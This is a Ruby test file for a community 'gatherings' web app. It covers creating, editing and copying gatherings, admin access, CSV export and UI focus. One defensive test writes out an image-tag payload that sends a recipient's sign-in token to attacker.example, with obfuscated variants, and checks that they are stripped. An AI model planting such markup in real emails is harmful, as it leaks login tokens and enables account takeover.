require_relative '../test_config'
require_relative '../helpers/gatherings_helpers'

# Creating, editing and copying a gathering, its features, site admins, and its pages and forms
class GatheringsTest < ActiveSupport::TestCase
  include Capybara::DSL
  include Rack::Test::Methods
  include GatheringsHelpers

  test 'creating a gathering' do
    covers_route 'GET /g/new'
    covers_route 'GET /gatherings'
    covers_route 'POST /g/new'
    account = FactoryBot.create(:account)
    gathering = FactoryBot.build_stubbed(:gathering)
    sign_in(account)
    click_link 'Gatherings'
    click_link 'All gatherings'
    within('#content') { click_link 'Create a gathering' }
    fill_in 'Name', with: gathering.name
    fill_in 'URL', with: gathering.slug
    click_link 'Next'
    click_link 'Next'
    click_link 'Next'
    click_link 'Next'
    click_button 'Create gathering'
    assert page.has_content? 'created the gathering'
    created = Gathering.find_by(slug: gathering.slug)
    assert_equal [gathering.name, account], [created.name, created.account]
    assert_equal true, created.memberships.find_by(account: account).admin
  end

  test 'editing a gathering' do
    covers_route 'GET /g/:slug/edit'
    covers_route 'POST /g/:slug/edit'
    create_gathering
    sign_in(@account)
    visit "/g/#{@gathering.slug}/edit"
    fill_in 'Name', with: (name = FactoryBot.build_stubbed(:gathering).name)
    click_button 'Update gathering'
    assert page.has_content? 'The gathering was saved'
    assert page.has_content? name
  end

  test 'a gathering edit that fails validation says it was not saved' do
    create_gathering
    sign_in(@account)
    visit "/g/#{@gathering.slug}/edit"
    # Past the browser's own check of the required field
    page.execute_script("document.querySelectorAll('[required]').forEach((field) => field.removeAttribute('required'))")
    fill_in 'Name', with: ''
    click_button 'Update gathering'
    assert page.has_content? 'Some errors prevented the gathering from being saved'
    assert_equal false, @gathering.reload.name.blank?
  end

  test 'copying a gathering without another admin destination redirects safely' do
    covers_route 'GET /g/:slug/copy'
    create_gathering
    sign_in(@account)

    visit "/g/#{@gathering.slug}"
    assert page.has_no_link? 'Copy'

    visit "/g/#{@gathering.slug}/copy"
    assert page.has_content? 'You need to be an admin of another gathering to copy into it.'
    assert page.has_current_path?("/g/#{@gathering.slug}", ignore_query: true)
  end

  test 'gathering welcome email cannot exfiltrate a sign-in token via an image' do
    create_gathering
    @gathering.set(
      welcome_email: '<p>Hi</p><img src="https://attacker.example/%recipient.token%"><p>[gathering_name]</p><p>[sign_in_details]</p>'
    )
    @gathering.update!(name: 'Gathering %recipient.token%')
    assert_equal 'Gathering', @gathering.name
    @gathering.update!(name: 'Gathering %recipient.tok%recipient.token%en%')
    refute_includes @gathering.name, '%recipient.token%'
    @gathering.update!(name: 'Gathering &lt;img src="https://name.example/x?t=&amp;#37;recipient.token&amp;#37;"&gt;')
    refute_includes @gathering.name, '%recipient'
    @gathering.set(name: 'Gathering %%recipient.firstname%% [sign_in_details]')
    sign_in_details = %(<a href="#{ENV['BASE_URI']}/g/#{@gathering.slug}?link_token=%recipient.token%">Sign in</a>)
    html = @gathering.welcome_email_html(sign_in_details)

    assert_match(/<p[^>]*>Gathering /, html)
    assert_includes html, "Gathering %%\u200Crecipient.firstname%% [sign_in_details]"

    refute_match(%r{src="[^"]*%recipient\.token%}, html)
    refute_match(/<img[^>]*name\.example/, html)
    assert_includes html, "#{ENV['BASE_URI']}/g/#{@gathering.slug}?link_token=%recipient.token%"
    assert_equal html.scan('link_token=%recipient.token%').size, html.scan('%recipient.token%').size
  end

  test 'comment cannot attach a post from another commentable' do
    covers_route 'POST /comment'
    create_two_gatherings
    team = @gathering.teams.find_by(name: 'General')
    other_team = @other_gathering.teams.create!(name: 'Kitchen', account: @other_account)
    other_post = other_team.posts.create!(subject: 'Private', account: @other_account)

    sign_in_with_rack(@account)
    post '/comment', comment: { commentable_type: 'Team', commentable_id: team.id, post_id: other_post.id, body: 'Hello' }

    assert_equal 404, last_response.status
    assert_equal 0, other_post.comments.count
  end

  test 'an edit form opened in the modal starts at its first field' do
    covers_route 'GET /g/:slug/rslots/:id/edit'
    create_gathering(privacy: 'open')
    rota = @gathering.rotas.create!(name: 'Kitchen', account: @account)
    Rslot.create!(name: 'Morning', rota: rota)
    sign_in(@account)
    visit "/g/#{@gathering.slug}/rotas/#{rota.id}"
    click_link 'Morning'
    within('#modal') { assert page.has_css?('input[name="rslot[name]"]:focus') }
  end

  test "on a touch screen an edit form opened in the modal doesn't focus its first field" do
    create_gathering(privacy: 'open')
    rota = @gathering.rotas.create!(name: 'Kitchen', account: @account)
    Rslot.create!(name: 'Morning', rota: rota)
    sign_in(@account)
    visit "/g/#{@gathering.slug}/rotas/#{rota.id}"
    # A phone's main pointer is a finger
    page.execute_script(<<~JS)
      const matchMedia = window.matchMedia.bind(window)
      window.matchMedia = (query) => query === '(pointer: coarse)' ? { matches: true } : matchMedia(query)
    JS
    click_link 'Morning'
    within('#modal') { assert page.has_field?('rslot[name]', with: 'Morning') }
    # Bootstrap focuses the modal itself, and nothing moves it to the field
    assert page.has_css?('#modal:focus')
    assert page.has_no_css?('input[name="rslot[name]"]:focus')
  end

  test 'the members table and the timetable render their rows with the page' do
    covers_route 'GET /g/:slug/membership_row/:id'
    covers_route 'GET /g/:slug/timetables/:id'
    create_gathering
    member = FactoryBot.create(:account, name: 'Member Person')
    @gathering.memberships.create!(account: member, added_by: @account)
    event = FactoryBot.create(:event, organisation: create_organisation, gathering: @gathering, last_saved_by: @account, name: 'Opening night')
    Ticket.create!(event: event, account: member, ticket_type: FactoryBot.create(:ticket_type, event: event, name: 'Early bird'), payment_completed: true)
    rota = @gathering.rotas.create!(name: 'Kitchen', account: @account)
    Shift.create!(account: member, role: Role.create!(name: 'Cook', rota: rota), rslot: Rslot.create!(name: 'Morning', rota: rota), rota: rota)
    timetable = @gathering.timetables.create!(name: 'Workshops', account: @account)
    tactivity = timetable.tactivities.create!(name: 'Yoga', account: member)
    tactivity.attendances.create!(account: member)

    sign_in_with_rack(@account)
    get "/g/#{@gathering.slug}/members"
    assert last_response.ok?
    row = last_response.body[/<tr data-pagelet-url="\/g\/#{@gathering.slug}\/membership_row\/#{@gathering.memberships.find_by(account: member).id}">.*?<\/tr>/m]
    assert_includes row, 'Member Person'
    assert_includes row, 'Early bird, Opening night'
    assert_includes row, 'Kitchen: Cook, Morning'
    assert_includes row, ERB::Util.h(@account.name) # proposed by
    get "/g/#{@gathering.slug}/membership_row/#{@gathering.memberships.find_by(account: member).id}"
    assert_includes last_response.body, 'Early bird, Opening night'

    get "/g/#{@gathering.slug}/timetables/#{timetable.id}"
    assert_includes last_response.body, '1 person interested'

    get "/g/#{@gathering.slug}/members.csv"
    member_row = CSV.parse(last_response.body, headers: true).find { |csv_row| csv_row['name'] == 'Member Person' }
    assert_equal @account.name, member_row['proposed_by']
  end

  test "the members CSV keeps each answer under its own question when a member has no joining answers" do
    covers_route 'GET /g/:slug/members'
    create_gathering
    @gathering.update!(joining_questions: 'Why join?', application_questions: 'Why apply?')
    member = FactoryBot.create(:account, name: 'Applicant Person')
    mapplication = @gathering.mapplications.create!(account: member, status: 'pending', answers: [['Why apply?', 'To help']])
    @gathering.memberships.create!(account: member, added_by: @account, mapplication: mapplication)

    sign_in_with_rack(@account)
    get "/g/#{@gathering.slug}/members.csv"
    member_row = CSV.parse(last_response.body, headers: true).find { |csv_row| csv_row['name'] == 'Applicant Person' }
    assert_nil member_row['Why join?']
    assert_equal 'To help', member_row['Why apply?']
  end

  test 'each of the six features can be enabled or disabled' do
    covers 'gatherings/optional-features@9dfad8'
    covers_route 'GET /g/:slug'
    features = { contributions: 'options', teams: 'teams', timetables: 'timetables/new', rotas: 'rotas/new', inventory: 'inventory', budget: 'budget' }
    create_gathering
    sign_in_with_rack(@account)

    get "/g/#{@gathering.slug}"
    features.each_value { |path| assert_includes last_response.body, %(href="/g/#{@gathering.slug}/#{path}") }

    @gathering.update!(features.keys.to_h { |feature| [:"enable_#{feature}", false] })
    get "/g/#{@gathering.slug}"
    assert last_response.ok?
    features.each_value { |path| refute_includes last_response.body, %(href="/g/#{@gathering.slug}/#{path}") }
  end

  test 'copying a gathering copies its timetables, rotas and options but not its members, payments, activities or shifts' do
    covers 'gatherings/copy-timetables@ed0f5d', 'gatherings/copy-rotas@c68086', 'gatherings/copy-options@a1c0af', 'gatherings/copy-not-members@0f6c02'
    covers_route 'POST /g/:slug/copy'
    create_two_gatherings
    @other_gathering.memberships.create!(account: @account, admin: true)
    member = FactoryBot.create(:account)
    membership = @gathering.memberships.create!(account: member)
    timetable = @gathering.timetables.create!(name: 'Workshops', account: @account)
    tslot = timetable.tslots.create!(name: '10am')
    space = timetable.spaces.create!(name: 'Dome')
    timetable.tactivities.create!(name: 'Yoga', account: member, tslot: tslot, space: space)
    rota = @gathering.rotas.create!(name: 'Kitchen', account: @account)
    role = Role.create!(name: 'Cook', rota: rota, worth: 2)
    rslot = Rslot.create!(name: 'Morning', rota: rota, worth: 3)
    Shift.create!(account: member, role: role, rslot: rslot, rota: rota)
    option = @gathering.options.create!(name: 'Cabin', description: 'Cosy', type: 'Accommodation', capacity: 4, cost: 50, split_cost: true, account: @account)
    option.optionships.create!(account: member, gathering: @gathering)
    Payment.create!(membership: membership, amount: 50, currency: 'GBP')

    sign_in(@account)
    visit "/g/#{@gathering.slug}"
    click_link 'Copy'
    find('select[name=gathering_id]').select @other_gathering.name
    click_button 'Copy'
    # Taken to the gathering copied into
    assert page.has_current_path?("/g/#{@other_gathering.slug}", ignore_query: true)
    @other_gathering.reload

    new_timetable = @other_gathering.timetables.find_by(name: 'Workshops')
    assert_equal ['10am'], new_timetable.tslots.pluck(:name)
    assert_equal ['Dome'], new_timetable.spaces.pluck(:name)
    new_rota = @other_gathering.rotas.find_by(name: 'Kitchen')
    assert_equal [['Cook', 2.0]], new_rota.roles.pluck(:name, :worth)
    assert_equal [['Morning', 3.0]], new_rota.rslots.pluck(:name, :worth)
    new_option = @other_gathering.options.find_by(name: 'Cabin')
    assert_equal ['Cosy', 'Accommodation', 4, 50, true], [new_option.description, new_option.type, new_option.capacity, new_option.cost, new_option.split_cost]

    refute @other_gathering.memberships.find_by(account: member)
    assert_equal 0, @other_gathering.payments.count
    assert_equal 0, @other_gathering.tactivities.count
    assert_equal 0, @other_gathering.shifts.count
    assert_equal 0, @other_gathering.optionships.count
  end

  test 'site admins can browse and administer every gathering without being a member, but not act as a member' do
    covers_route 'GET /g/:slug/todos'
    covers_route 'POST /g/:slug/unsubscribe'
    create_gathering(privacy: 'secret', listed: false)
    team = @gathering.teams.create!(name: 'Kitchen', account: @account)
    rota = @gathering.rotas.create!(name: 'Bar', account: @account)
    @gathering.rotas.create!(name: 'Door', account: @account) # with one rota, the rotas overview redirects to it
    timetable = @gathering.timetables.create!(name: 'Workshops', account: @account)
    member = FactoryBot.create(:account, name: 'Member Person')
    @gathering.memberships.create!(account: member)
    @gathering.options.create!(name: 'Tent', type: 'Accommodation', account: @account).optionships.create!(account: member, gathering: @gathering)
    shift = Shift.create!(account: member, role: Role.create!(name: 'Cook', rota: rota), rslot: Rslot.create!(name: 'Morning', rota: rota), rota: rota)
    site_admin = FactoryBot.create(:account, admin: true)
    outsider = FactoryBot.create(:account)

    sign_in_with_rack(outsider)
    get '/gatherings'
    assert_not_includes last_response.body, @gathering.name
    get "/g/#{@gathering.slug}/members"
    assert last_response.redirect?

    sign_in_with_rack(site_admin)
    get '/gatherings'
    assert_includes last_response.body, @gathering.name
    [
      '', '/todos', '/members', '/applications', '/applications/paused', '/threshold', '/options', '/teams', "/teams/#{team.id}",
      '/rotas', "/rotas/#{rota.id}", '/timetables', "/timetables/#{timetable.id}", '/inventory', '/budget', '/payments', '/edit'
    ].each do |path|
      get "/g/#{@gathering.slug}#{path}"
      assert last_response.ok?, "GET /g/#{@gathering.slug}#{path} returned #{last_response.status}"
    end

    get "/g/#{@gathering.slug}/options"
    assert_includes last_response.body, 'Member Person'

    get "/g/#{@gathering.slug}/shifts/#{shift.id}/edit"
    assert last_response.ok?
    post "/g/#{@gathering.slug}/shifts/#{shift.id}/destroy"
    refute Shift.find(shift.id)

    post "/g/#{@gathering.slug}/rotas/#{rota.id}/destroy"
    refute @gathering.rotas.find(rota.id)

    post "/g/#{@gathering.slug}/teams/new", team: { name: 'Garden' }
    assert last_response.redirect?
    refute @gathering.teams.find_by(name: 'Garden')
    post "/g/#{@gathering.slug}/unsubscribe"
    assert last_response.redirect?
    refute @gathering.memberships.find_by(account: site_admin)
  end

  test "admin pages' nav shows what the viewer has paid when they're a member, site admins included, and nothing for a site admin who isn't" do
    create_gathering
    create_rota
    shift = Shift.create!(account: @account, role: @role, rslot: @rslot, rota: @rota)
    option = @gathering.options.create!(name: 'Tent', type: 'Accommodation', cost: 10, account: @account)
    paths = ['/edit', '/rotas/new', "/shifts/#{shift.id}/edit", "/options/#{option.id}/edit"]
    site_admin = FactoryBot.create(:account, admin: true)
    member_site_admin = FactoryBot.create(:account, admin: true)
    @gathering.memberships.create!(account: member_site_admin)
    outsider = FactoryBot.create(:account)

    { @account => true, member_site_admin => true, site_admin => false }.each do |viewer, member|
      sign_in_with_rack(viewer)
      paths.each do |path|
        get "/g/#{@gathering.slug}#{path}"
        assert last_response.ok?, path
        assert_includes last_response.body, 'id="gathering-nav"', path
        assert_equal member, last_response.body.include?('contribution-label'), path
      end
      # The form shown again, refused because the shift can't go to someone who isn't a member
      post "/g/#{@gathering.slug}/shifts/#{shift.id}/edit", shift: { account_id: outsider.id }
      assert last_response.ok?
      assert_equal member, last_response.body.include?('contribution-label')
    end
  end

  test "an admin page looks the viewer's membership up once" do
    create_gathering
    sign_in_with_rack(@account)
    lookups = mongo_commands_during { get "/g/#{@gathering.slug}/rotas/new" }.count do |command|
      command['find'] == 'memberships' && command['filter'].slice('gathering_id', 'account_id') == { 'gathering_id' => @gathering.id, 'account_id' => @account.id }
    end
    assert last_response.ok?
    assert_equal 1, lookups
  end
end
